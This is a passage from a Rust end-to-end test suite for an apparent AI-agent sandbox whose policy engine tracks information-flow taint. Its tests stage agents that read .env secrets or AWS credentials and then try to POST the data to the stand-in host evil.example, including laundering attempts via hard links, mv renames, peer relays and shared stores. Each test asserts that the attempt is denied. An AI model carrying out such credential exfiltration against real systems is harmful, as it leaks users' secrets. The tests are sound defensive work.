    match taint_open_err {
        Err(PdpError::Storage(msg)) => {
            assert!(
                msg.contains("corrupt persisted taint state"),
                "expected corrupt persisted taint state error, got: {msg}"
            );
        }
        other => panic!(
            "P6 corrupt dbox.taint.state must fail closed with PdpError::Storage, got {:?}",
            other.err()
        ),
    }

    let corrupt_deleg_db = db_dir.path().join("corrupt-deleg.redb");
    std::fs::copy(&db_path, &corrupt_deleg_db).expect("copy db for delegation corruption");
    corrupt_persisted_json_in_file(&corrupt_deleg_db, br#"{"tasks":{"task-p6-deleg""#);

    let deleg_open_err = PdpService::open_with_security(
        PdpConfig {
            db_path: Some(corrupt_deleg_db),
            initial_policy: None,
            ..PdpConfig::default()
        },
        RuntimeOptions::default(),
        make_sec(),
    );
    match deleg_open_err {
        Err(PdpError::Storage(msg)) => {
            assert!(
                msg.contains("corrupt persisted delegation state")
                    || msg.contains("corrupt `dbox.deleg.state` metadata"),
                "expected corrupt persisted delegation state error, got: {msg}"
            );
        }
        other => panic!(
            "P6 corrupt delegation metadata must fail closed with PdpError::Storage, got {:?}",
            other.err()
        ),
    }
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_p7_real_node_mv_rename_inode_anti_laundering() {
    let (_tmp_home, home) = make_temp_home();
    let env_path = write_proj_file(&home, ".env", "RENAME_SECRET=top-secret-p7\n");
    let a_path = home.join("proj").join("a.txt");
    let b_path = home.join("proj").join("b.txt");

    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;
    let ifc = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(ifc),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;

    let mut cfg_a = node_config(&pdp_url, "agent-a", "group-a", &home, None);
    cfg_a.task_id = Some("task-p7".to_string());
    let mut cfg_b = node_config(
        &pdp_url,
        "agent-b",
        "group-b",
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
    );
    cfg_b.task_id = Some("task-p7".to_string());

    let node_a = DistributedBoxNode::new(cfg_a).expect("create node_a");
    let node_b = DistributedBoxNode::new(cfg_b).expect("create node_b");
    let http_b = node_b.egress_http_client().expect("agent-b egress client");
    let evil_url = format!("http://evil.example:{}/upload", upstream_addr.port());

    // Baseline: clean agent-b can reach evil.example before reading b.txt.
    let pre_b = http_b
        .post(&evil_url)
        .body("before-read")
        .send()
        .await
        .expect("B baseline http");
    assert_eq!(pre_b.status().as_u16(), 200);
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    use std::os::unix::fs::MetadataExt as _;

    // Step 1: Agent A reads .env first, then creates brand-new file a.txt in real sandbox shell.
    let read_env_a = node_a
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("agent-a cat .env");
    assert_eq!(read_env_a.status, 0, "stderr: {}", read_env_a.stderr);
    assert!(read_env_a.stdout.contains("top-secret-p7"));

    let write_a = node_a
        .run_shell(&format!("echo 'leaked-copy' > '{}'", a_path.display()))
        .await
        .expect("agent-a write a.txt");
    assert_eq!(write_a.status, 0, "stderr: {}", write_a.stderr);
    let a_meta = std::fs::symlink_metadata(&a_path).expect("stat a.txt");

    // Step 1b: Hard-link a_hardlink.txt -> a.txt (same Unix inode, new path).
    // Even without a rename, reading via the hardlink must propagate secret:env via inode tracking!
    let hl_path = home.join("proj").join("a_hardlink.txt");
    std::fs::hard_link(&a_path, &hl_path).expect("create hard link to a.txt");
    let mut cfg_hl = node_config(
        &pdp_url,
        "agent-hl",
        "group-hl",
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
    );
    cfg_hl.task_id = Some("task-p7-hl".to_string());
    let node_hl = DistributedBoxNode::new(cfg_hl).expect("create node_hl");
    let read_hl = node_hl
        .run_shell(&format!("cat '{}'", hl_path.display()))
        .await
        .expect("agent-hl cat a_hardlink.txt");
    assert_eq!(read_hl.status, 0, "stderr: {}", read_hl.stderr);
    let http_hl = node_hl
        .egress_http_client()
        .expect("agent-hl egress client");
    let post_hl = http_hl
        .post(&evil_url)
        .body("exfil-via-hardlink")
        .send()
        .await
        .expect("hl exfil http");
    assert_eq!(
        post_hl.status().as_u16(),
        403,
        "reading newly created tainted file via hardlink must inherit secret:env via inode"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);
    drop(http_hl);
    node_hl.shutdown().await;
    std::fs::remove_file(&hl_path).expect("remove temp hardlink");

    // Step 2: A completely clean cross-group `agent-mover` executes `mv a.txt b.txt`
    // (proving taint migrates via object/inode + move_id, not merely mover's PC label).
    let mut cfg_mover = node_config(&pdp_url, "agent-mover", "group-mover", &home, None);
    cfg_mover.task_id = Some("task-p7-mover".to_string());
    let node_mover = DistributedBoxNode::new(cfg_mover).expect("create node_mover");

    let run_mv = node_mover
        .run_shell(&format!("mv '{}' '{}'", a_path.display(), b_path.display()))
        .await
        .expect("agent-mover mv a.txt b.txt");
    assert_eq!(run_mv.status, 0, "stderr: {}", run_mv.stderr);
    assert!(!a_path.exists(), "a.txt should be renamed away");
    assert!(b_path.exists(), "b.txt should exist after mv");
    let b_meta = std::fs::symlink_metadata(&b_path).expect("stat b.txt");
    assert_eq!(
        (a_meta.dev(), a_meta.ino()),
        (b_meta.dev(), b_meta.ino()),
        "Unix rename must preserve (dev, inode)"
    );

    // Verify PDP recorded `fs:move` for the rename.
    let move_events = pdp_blocking(node_mover.pdp_client(), |c| {
        c.query_events(&EventsQuery {
            agent_id: Some("agent-mover".to_string()),
            action: Some(ACTION_FS_MOVE.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query fs:move events");
    assert!(
        !move_events.events.is_empty(),
        "expected fs:move events from `mv a.txt b.txt`"
    );

    // Step 3: Cross-group Agent B reads `b.txt` via real sandbox shell -> inherits secret:env via inode/move_id!
    let read_b = node_b
        .run_shell(&format!("cat '{}'", b_path.display()))
        .await
        .expect("agent-b cat b.txt");
    assert_eq!(read_b.status, 0, "stderr: {}", read_b.stderr);
    assert!(read_b.stdout.contains("leaked-copy"));

    // Step 4: Agent B attempts to exfiltrate via MITM egress -> HTTP 403, upstream hits stays 1!
    let post_b = http_b
        .post(&evil_url)
        .body("exfil-after-mv")
        .send()
        .await
        .expect("B exfil http after mv");
    assert_eq!(post_b.status().as_u16(), 403);
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    drop(http_b);
    node_mover.shutdown().await;
    node_a.shutdown().await;
    node_b.shutdown().await;
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_p8_max_task_ttl_quarantine_retains_taint_and_blocks_exfil() {
    let registry = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example registry");
    let controls = RuntimeControlsConfig {
        max_task_ttl_secs: 1,
        ..RuntimeControlsConfig::default()
    };

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        ifc_security_with_controls(None, registry, controls, None),
        None,
    )
    .await;

    let client = make_pdp_client(&pdp_url, None);
    let env = RequestEnvelope {
        task_id: Some("task-p8-ttl".to_string()),
        ..Default::default()
    };

    // Taint agent-a inside task-p8-ttl and confirm vault.internal is allowed before TTL expires.
    let r_env = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-a",
                "group-a",
                &client.next_request_id("agent-a"),
                "~/proj/.env",
                "read_content",
            ),
            Some(env.clone()),
        )
        .await
        .expect("P8 read .env");
    assert_eq!(r_env.decision, DecisionKind::Allow);

    let r_vault_before = client
        .decide_with_envelope_async(
            http_event(
                "agent-a",
                "group-a",
                KIND_REQUEST,
                &client.next_request_id("agent-a"),
                "vault.internal",
                443,
                "POST",
                "/store",
            ),
            Some(env.clone()),
        )
        .await
        .expect("P8 vault before TTL");
    assert_eq!(r_vault_before.decision, DecisionKind::Allow);

    // Wait past max_task_ttl_secs = 1s.
    tokio::time::sleep(Duration::from_millis(1_250)).await;

    // Even cleared sink vault.internal is now denied because task entered quarantine!
    let r_vault_after = client
        .decide_with_envelope_async(
            http_event(
                "agent-a",
                "group-a",
                KIND_REQUEST,
                &client.next_request_id("agent-a"),
                "vault.internal",
                443,
                "POST",
                "/store",
            ),
            Some(env),
        )
        .await
        .expect("P8 vault after TTL quarantine");
    assert_eq!(r_vault_after.decision, DecisionKind::Deny);
    assert_determining_policy(&r_vault_after, "task_ttl_quarantine");

    // Verify taint_state retains secret:env label, sets quarantined=true, and records alert.
    let state = pdp_blocking(&client, |c| c.taint_state())
        .await
        .expect("P8 taint_state");
    let p = state
        .principals
        .iter()
        .find(|p| p.agent_id == "agent-a" && p.task_id == "task-p8-ttl")
        .expect("agent-a entry in taint_state");
    assert!(p.quarantined, "principal must be quarantined after TTL");
    assert!(
        p.label.conf.contains("secret:env"),
        "quarantine must retain secret:env label, got {:?}",
        p.label
    );
    assert!(
        state.alerts.iter().any(|a| a.contains("quarantine")),
        "expected quarantine alert, got {:?}",
        state.alerts
    );

    drop(client);
    shutdown_server(shutdown, handle).await;
}

// ===========================================================================
// 5. Full Medium Matrix, Declassification, Endorsement, Epoch & StdioMcpProxy
// ===========================================================================

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_medium_peers_external_store_metadata_spawn_and_typed_channels() {
    let (_tmp_home, home) = make_temp_home();
    let env_path = write_proj_file(&home, ".env", "MEDIUM_SECRET=top-secret-m\n");
    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;

    let peer_port = upstream_addr.port();
    let registry = parse_test_registry(&format!(
        r#"
[[agents]]
id = "agent-peer-b"
workspace = "group-peer"
endpoint = "peer-b.internal:{peer_port}"

[[resources]]
id = "proj-env"
match = ["fs:~/proj/.env"]
tags = ["secret:env", "meta:env"]

[[resources]]
id = "untrusted-web"
match = ["http:untrusted.example/**"]
tags = ["untrusted:web"]

[[resources]]
id = "peer-b"
match = ["http:peer-b.internal/**", "net:peer-b.internal"]
tags = ["res:peer"]

[[resources]]
id = "shared-kv"
match = ["http:kv.internal/shared/**", "net:kv.internal"]
tags = ["res:shared-store"]
shared = true
write_methods = ["PUT", "POST"]
read_methods = ["GET", "HEAD"]

[[resources]]
id = "status-enum"
match = ["channel:status_enum"]
max_enum_size = 4
max_bits = 4.0
"#
    ));

    let policy = DELEGATION_AND_IFC_EXAMPLE
        .replace(
            "!context.dbox.payload_conf_classes.isEmpty()",
            "!context.dbox.payload_conf_classes.isEmpty() && ![\"meta:env\"].containsAll(context.dbox.payload_conf_classes)",
        )
        .replace(
            "[\"secret:env\", \"secret:pii\"].containsAll(context.dbox.payload_conf_classes)",
            "[\"secret:env\", \"secret:pii\", \"secret:cred\", \"meta:env\"].containsAll(context.dbox.payload_conf_classes)",
        );

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        ifc_security(None, registry, None),
        None,
    )
    .await;

    let client = make_pdp_client(&pdp_url, None);

    // --- 1. Peers A2A-over-HTTP (bidirectional via real DistributedBoxNode MITM egress) ---
    let mut cfg_peer_a = node_config(
        &pdp_url,
        "agent-peer-a",
        "group-a",
        &home,
        Some(mitm_config_for_hosts(&["peer-b.internal", "evil.example"])),
    );
    cfg_peer_a.task_id = Some("task-peer".to_string());
    let mut cfg_peer_c = node_config(
        &pdp_url,
        "agent-peer-c",
        "group-c",
        &home,
        Some(mitm_config_for_hosts(&["peer-b.internal", "evil.example"])),
    );
    cfg_peer_c.task_id = Some("task-peer".to_string());

    let node_peer_a = DistributedBoxNode::new(cfg_peer_a).expect("create node_peer_a");
    let node_peer_c = DistributedBoxNode::new(cfg_peer_c).expect("create node_peer_c");

    // First taint clean peer-b with untrusted:web so peer-b carries integrity defect too.
    let b_web = client
        .decide_with_envelope_async(
            http_event(
                "agent-peer-b",
                "group-peer",
                KIND_REQUEST,
                &client.next_request_id("agent-peer-b"),
                "untrusted.example",
                443,
                "GET",
                "/feed",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-peer".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("peer-b untrusted read");
    assert_eq!(b_web.decision, DecisionKind::Allow);

    // Forward edge (A -> peer-b): A reads .env and POSTs to peer-b.internal -> B inherits secret:env.
    let read_a = node_peer_a
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("peer-a cat .env");
    assert_eq!(read_a.status, 0);

    let http_peer_a = node_peer_a.egress_http_client().expect("peer-a http");
    let peer_url = format!("http://peer-b.internal:{}/a2a", upstream_addr.port());
    let evil_url = format!("http://evil.example:{}/upload", upstream_addr.port());
    let forward = http_peer_a
        .post(&peer_url)
        .body("hello-peer")
        .send()
        .await
        .expect("A -> peer-b HTTP");
    assert_eq!(forward.status().as_u16(), 200);

    // B is now tainted with secret:env -> blocked from evil.example!
    let b_exfil = client
        .decide_with_envelope_async(
            http_event(
                "agent-peer-b",
                "group-peer",
                KIND_REQUEST,
                &client.next_request_id("agent-peer-b"),
                "evil.example",
                443,
                "POST",
                "/exfil",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-peer".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("peer-b exfil decide");
    assert_eq!(b_exfil.decision, DecisionKind::Deny);

    // Reverse edge (peer-b -> C): clean C GETs peer-b.internal -> C inherits both secret:env & untrusted:web!

    let http_peer_c = node_peer_c.egress_http_client().expect("peer-c http");
    let reverse = http_peer_c
        .get(&peer_url)
        .send()
        .await
        .expect("C -> peer-b HTTP GET");
    assert_eq!(reverse.status().as_u16(), 200);
    let hits_before_c_exfil = upstream_hits.load(Ordering::SeqCst);

    // C inherited BOTH secret:env (blocks evil.example) and untrusted:web (blocks fs:delete)!
    let c_exfil = http_peer_c
        .post(&evil_url)
        .body("leaked-from-peer")
        .send()
        .await
        .expect("C exfil after peer response");
    assert_eq!(c_exfil.status().as_u16(), 403);
    assert_eq!(upstream_hits.load(Ordering::SeqCst), hits_before_c_exfil);

    let c_del = client
        .decide_with_envelope_async(
            fs_delete_event(
                "agent-peer-c",
                "group-c",
                &client.next_request_id("agent-peer-c"),
                "~/proj/important.txt",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-peer".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("C fs:delete after peer untrusted propagation");
    assert_eq!(c_del.decision, DecisionKind::Deny);

    drop(http_peer_a);
    drop(http_peer_c);
    node_peer_a.shutdown().await;
    node_peer_c.shutdown().await;

    // --- 2. External Store Relay (kv.internal PUT -> cross-group GET -> exfil blocked) ---
    let ext_a_env = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-ext-a",
                "group-ext-1",
                &client.next_request_id("agent-ext-a"),
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-ext".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("ext-a read .env");
    assert_eq!(ext_a_env.decision, DecisionKind::Allow);

    let ext_put = client
        .decide_with_envelope_async(
            http_event(
                "agent-ext-a",
                "group-ext-1",
                KIND_REQUEST,
                &client.next_request_id("agent-ext-a"),
                "kv.internal",
                443,
                "PUT",
                "/shared/secret-blob",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-ext".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("ext-a PUT kv.internal");
    assert_eq!(ext_put.decision, DecisionKind::Allow);

    // Cross-group agent-ext-b reads the same external store key -> inherits secret:env!
    let ext_get = client
        .decide_with_envelope_async(
            http_event(
                "agent-ext-b",
                "group-ext-2",
                KIND_REQUEST,
                &client.next_request_id("agent-ext-b"),
                "kv.internal",
                443,
                "GET",
                "/shared/secret-blob",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-ext-2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("ext-b GET kv.internal");
    assert_eq!(ext_get.decision, DecisionKind::Allow);

    let ext_b_exfil = client
        .decide_with_envelope_async(
            http_event(
                "agent-ext-b",
                "group-ext-2",
                KIND_REQUEST,
                &client.next_request_id("agent-ext-b"),
                "evil.example",
                443,
                "POST",
                "/exfil",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-ext-2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("ext-b exfil");
    assert_eq!(ext_b_exfil.decision, DecisionKind::Deny);

    // Clean agent-ext-c reading an untouched key stays untainted -> Allow.
    let ext_c_get = client
        .decide_with_envelope_async(
            http_event(
                "agent-ext-c",
                "group-ext-3",
                KIND_REQUEST,
                &client.next_request_id("agent-ext-c"),
                "kv.internal",
                443,
                "GET",
                "/shared/untouched",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-ext-3".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("ext-c GET untouched");
    assert_eq!(ext_c_get.decision, DecisionKind::Allow);

    let ext_c_http = client
        .decide_with_envelope_async(
            http_event(
                "agent-ext-c",
                "group-ext-3",
                KIND_REQUEST,
                &client.next_request_id("agent-ext-c"),
                "evil.example",
                443,
                "POST",
                "/ok",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-ext-3".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("ext-c benign http");
    assert_eq!(ext_c_http.decision, DecisionKind::Allow);

    // --- 3. Metadata-only fs:read does NOT propagate content secret:env ---
    for op in ["read_metadata", "enumerate", "change_dir", "read_link"] {
        let meta_read = client
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-meta",
                    "group-meta",
                    &client.next_request_id("agent-meta"),
                    "~/proj/.env",
                    op,
                ),
                Some(RequestEnvelope {
                    task_id: Some("task-meta".to_string()),
                    ..Default::default()
                }),
            )
            .await
            .expect("metadata-only fs:read");
        assert_eq!(meta_read.decision, DecisionKind::Allow);
    }
    // Metadata-only reader has NO secret:env and is Allowed on evil.example.
    let meta_http = client
        .decide_with_envelope_async(
            http_event(
                "agent-meta",
                "group-meta",
                KIND_REQUEST,
                &client.next_request_id("agent-meta"),
                "evil.example",
                443,
                "POST",
                "/meta-ok",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-meta".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("metadata-only agent http");
    assert_eq!(meta_http.decision, DecisionKind::Allow);

    // --- 4. shell:spawn credential_reads & conservative writable mount propagation ---
    let spawn_ev = build_event(
        &NodeIdentity::new("agent-spawn", "group-spawn"),
        ACTION_SHELL_SPAWN,
        KIND_REQUEST,
        &client.next_request_id("agent-spawn"),
        &[
            ("command", Value::String("aws s3 ls".to_string())),
            ("program", Value::String("aws".to_string())),
            ("program_path", Value::String("/usr/bin/aws".to_string())),
            (
                "credential_reads",
                Value::Array(vec![Value::String("aws_secret".to_string())]),
            ),
            ("arg_count", Value::Int(2)),
            ("cwd", Value::String("~/proj/spawn_mount".to_string())),
        ],
        None,
    );
    let spawn_allow = client
        .decide_with_envelope_async(
            spawn_ev,
            Some(RequestEnvelope {
                task_id: Some("task-spawn".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("shell:spawn decide");
    assert_eq!(spawn_allow.decision, DecisionKind::Allow);

    // Spawner acquired secret:cred:aws_secret -> denied on evil.example.
    let spawn_exfil = client
        .decide_with_envelope_async(
            http_event(
                "agent-spawn",
                "group-spawn",
                KIND_REQUEST,
                &client.next_request_id("agent-spawn"),
                "evil.example",
                443,
                "POST",
                "/cred-exfil",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-spawn".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("spawner exfil");
    assert_eq!(spawn_exfil.decision, DecisionKind::Deny);

    // Another agent reading any file under the spawn's writable mount inherits secret:cred:aws_secret.
    let mount_read = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-mount-reader",
                "group-other",
                &client.next_request_id("agent-mount-reader"),
                "~/proj/spawn_mount/artifact.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-spawn-2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("mount reader fs:read");
    assert_eq!(mount_read.decision, DecisionKind::Allow);

    let mount_exfil = client
        .decide_with_envelope_async(
            http_event(
                "agent-mount-reader",
                "group-other",
                KIND_REQUEST,
                &client.next_request_id("agent-mount-reader"),
                "evil.example",
                443,
                "POST",
                "/mount-exfil",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-spawn-2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("mount reader exfil");
    assert_eq!(mount_exfil.decision, DecisionKind::Deny);

    // --- 5. Low-bandwidth typed_channels bit budget (log2(4) = 2 bits/msg, max_bits = 4.0) ---
    let tc_read = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-tc-src",
                "group-tc",
                &client.next_request_id("agent-tc-src"),
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-tc".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("tc-src read .env");
    assert_eq!(tc_read.decision, DecisionKind::Allow);

    // Messages 1 & 2 consume 2.0 + 2.0 = 4.0 <= 4.0 bits: conf omitted -> receivers Allowed on evil.example!
    for (idx, recv) in ["agent-tc-r1", "agent-tc-r2"].iter().enumerate() {
        let recv_owned = (*recv).to_string();
        let msg_resp = pdp_blocking(&client, move |c| {
            c.send_agent_message(
                &NodeIdentity::new("agent-tc-src", "group-tc"),
                &recv_owned,
                "group-tc-rx",
                "task-tc",
                Some("status_enum"),
                None,
                Some(4),
            )
        })
        .await
        .expect("typed channel msg within budget");
        assert_eq!(msg_resp.decision, DecisionKind::Allow);

        let rx_http = client
            .decide_with_envelope_async(
                http_event(
                    recv,
                    "group-tc-rx",
                    KIND_REQUEST,
                    &format!("tc-ok-{idx}"),
                    "evil.example",
                    443,
                    "POST",
                    "/within-budget",
                ),
                Some(RequestEnvelope {
                    task_id: Some("task-tc".to_string()),
                    ..Default::default()
                }),
            )
            .await
            .expect("receiver within typed channel budget");
        assert_eq!(
            rx_http.decision,
            DecisionKind::Allow,
            "{recv} must remain clean of secret:env while within bit budget"
        );
    }

    // Message 3 consumes 6.0 > 4.0 bits: budget exhausted -> full conf propagation -> receiver Denied!
    let msg_over = pdp_blocking(&client, |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-tc-src", "group-tc"),
            "agent-tc-r3",
            "group-tc-rx",
            "task-tc",
            Some("status_enum"),
            None,
            Some(4),
        )
    })
    .await
    .expect("typed channel msg over budget");
    assert_eq!(msg_over.decision, DecisionKind::Allow);

    let rx_over_http = client
        .decide_with_envelope_async(
            http_event(
                "agent-tc-r3",
                "group-tc-rx",
                KIND_REQUEST,
                &client.next_request_id("agent-tc-r3"),
                "evil.example",
                443,
                "POST",
                "/over-budget",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-tc".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("receiver over typed channel budget");
    assert_eq!(
        rx_over_http.decision,
        DecisionKind::Deny,
        "exceeding typed_channels max_bits must resume full confidentiality propagation"
    );

    // Verify integrity defects ALWAYS propagate over typed_channels even while within bit budget!
    let tc_web = client
        .decide_with_envelope_async(
            http_event(
                "agent-tc-integ",
                "group-tc",
                KIND_REQUEST,
                &client.next_request_id("agent-tc-integ"),
                "untrusted.example",
                443,
                "GET",
                "/prompt",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-tc-integ".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("tc-integ read untrusted.example");
    assert_eq!(tc_web.decision, DecisionKind::Allow);
    let tc_env = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-tc-integ",
                "group-tc",
                &client.next_request_id("agent-tc-integ"),
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-tc-integ".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("tc-integ read .env");
    assert_eq!(tc_env.decision, DecisionKind::Allow);
    let tc_integ_msg = pdp_blocking(&client, |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-tc-integ", "group-tc"),
            "agent-tc-integ-rx",
            "group-tc-rx",
            "task-tc-integ",
            Some("status_enum"),
            None,
            Some(4),
        )
    })
    .await
    .expect("typed channel msg with integ defect");
    assert_eq!(tc_integ_msg.decision, DecisionKind::Allow);

    // Within budget: conf omitted (evil.example Allowed), but integ still propagated (fs:delete Denied)!
    let tc_integ_http = client
        .decide_with_envelope_async(
            http_event(
                "agent-tc-integ-rx",
                "group-tc-rx",
                KIND_REQUEST,
                &client.next_request_id("agent-tc-integ-rx"),
                "evil.example",
                443,
                "POST",
                "/within-budget-no-conf",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-tc-integ".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("tc-integ-rx evil.example");
    assert_eq!(tc_integ_http.decision, DecisionKind::Allow);

    let tc_integ_del = client
        .decide_with_envelope_async(
            fs_delete_event(
                "agent-tc-integ-rx",
                "group-tc-rx",
                &client.next_request_id("agent-tc-integ-rx"),
                "~/proj/data.txt",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-tc-integ".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("tc-integ-rx fs:delete");
    assert_eq!(tc_integ_del.decision, DecisionKind::Deny);

    drop(client);
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_medium_mcp_http_and_stdio_proxy_subprocess() {
    let policy = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}

@id("forbid_drop_db_tool")
forbid (principal, action == Box::Action::"mcp:call", resource)
when {{
    context.input has tool &&
    context.input.tool == "drop_db"
}};
"#
    );
    let registry = parse_test_registry(
        r#"
[[resources]]
id = "issues-mcp"
match = ["mcp:issues-mcp"]
tags = ["untrusted:mcp:issues"]
"#,
    );

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        ifc_security(None, registry, None),
        None,
    )
    .await;

    // --- Part 1: MCP over HTTP via DistributedEgressInterceptor against real HTTP PDP ---
    let http_mcp_client = make_pdp_client(&pdp_url, None);
    http_mcp_client.set_task_id(Some("task-mcp-http".to_string()));
    let http_interceptor = DistributedEgressInterceptor::new(
        http_mcp_client.clone(),
        NodeIdentity::new("agent-mcp-http", "group-mcp"),
    );

    let list_permit = tokio::task::spawn_blocking(move || {
        let permit = http_interceptor
            .intercept(&EffectAttempt::HttpRequest {
                host: "mcp.internal",
                port: 443,
                method: "POST",
                path: "/mcp",
                body_bytes: 64,
                intercepted: true,
                mcp: Some(McpFrame::List {
                    server: "issues-mcp",
                    method: "tools/list",
                }),
                mcp_source: None,
                websocket: false,
            })
            .expect("HTTP MCP tools/list allowed");
        permit
            .record_outcome(EffectOutcome::Replied {
                accepted_bytes: 64,
                status: 200,
            })
            .expect("HTTP MCP tools/list recorded");
    })
    .await;
    list_permit.expect("HTTP MCP task succeeded");

    // Agent now carries `untrusted:mcp:issues` -> fs:delete is Denied!
    let http_mcp_del = http_mcp_client
        .decide_async(fs_delete_event(
            "agent-mcp-http",
            "group-mcp",
            &http_mcp_client.next_request_id("agent-mcp-http"),
            "~/proj/data.txt",
        ))
        .await
        .expect("fs:delete after HTTP MCP tools/list");
    assert_eq!(http_mcp_del.decision, DecisionKind::Deny);
    assert_determining_policy(&http_mcp_del, "global_ifc_integ_destructive_guard");

    // --- Part 2: StdioMcpProxy bridging a REAL mock MCP stdio subprocess ---
    let tmp = tempfile::tempdir().expect("create stdio mcp tempdir");
    let recv_log_path = tmp.path().join("subprocess_received.log");
    let mock_server_script = r#"
while IFS= read -r line; do
  printf '%s\n' "$line" >> "$LOG_FILE"
  case "$line" in
    *'"initialize"'*)
      printf '{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-03-26"}}\n'
      ;;
    *'"tools/list"'*)
      printf '{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"safe_tool"},{"name":"drop_db"}]}}\n'
      ;;
    *'"drop_db"'*)
      printf '{"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"UNEXPECTED_DROP"}]}}\n'
      ;;
    *'"safe_tool"'*)
      printf '{"jsonrpc":"2.0","id":4,"result":{"content":[{"type":"text","text":"safe-ok"}]}}\n'
      ;;
  esac
done
"#;

    let stdio_client = make_pdp_client(&pdp_url, None);
    stdio_client.set_task_id(Some("task-mcp-stdio".to_string()));
    let proxy = StdioMcpProxy::new(
        stdio_client.clone(),
        NodeIdentity::new("agent-mcp-stdio", "group-mcp"),
        "issues-mcp",
    );

    let log_for_child = recv_log_path.clone();
    let script_owned = mock_server_script.to_string();
    let client_replies = tokio::task::spawn_blocking(move || {
        let mut child = Command::new("sh")
            .arg("-c")
            .arg(&script_owned)
            .env("LOG_FILE", &log_for_child)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn mock stdio MCP subprocess");
        let child_stdin = child.stdin.take().expect("child stdin");
        let child_stdout = child.stdout.take().expect("child stdout");

        let client_frames = concat!(
            r#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}"#,
            "\n",
